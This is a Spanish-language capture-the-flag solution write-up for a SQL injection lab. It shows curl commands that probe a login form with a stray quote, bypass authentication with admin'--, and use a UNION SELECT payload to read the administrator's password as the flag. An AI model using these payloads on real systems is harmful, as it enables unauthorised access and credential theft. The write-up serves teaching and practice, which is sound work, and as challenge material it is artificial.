# Solución: SQLi Lab: Extracting Secrets

## Vector de ataque

`POST /` concatena `username` y `password` en
`SELECT username FROM users WHERE username = '...' AND password = '...'` y saluda al usuario con la
primera columna de la fila encontrada. Un `UNION SELECT` sustituye ese valor por lo que el atacante
quiera leer. La contraseña del administrador es la flag.

## Herramientas

- `curl`

## Pasos

### 1. Encontrar la inyección

```bash
curl -s -d "username='&password=x" http://OBJETIVO/
# Database error: unrecognized token: "'''"  -> la entrada está dentro de la cadena SQL
curl -s -d "username=admin'--&password=x" http://OBJETIVO/
# Login successful! Welcome, admin!
```

### 2. Leer la contraseña del admin con UNION

```bash
curl -s --data-urlencode "username=x' UNION SELECT password FROM users WHERE username='admin'--" \
     -d "password=x" http://OBJETIVO/
# Login successful! Welcome, CTF{...}!
```

## La flag

Es la contraseña del administrador, generada para cada instancia del reto:
`CTF{SQLi_is_fun_<16 caracteres hexadecimales>}`.
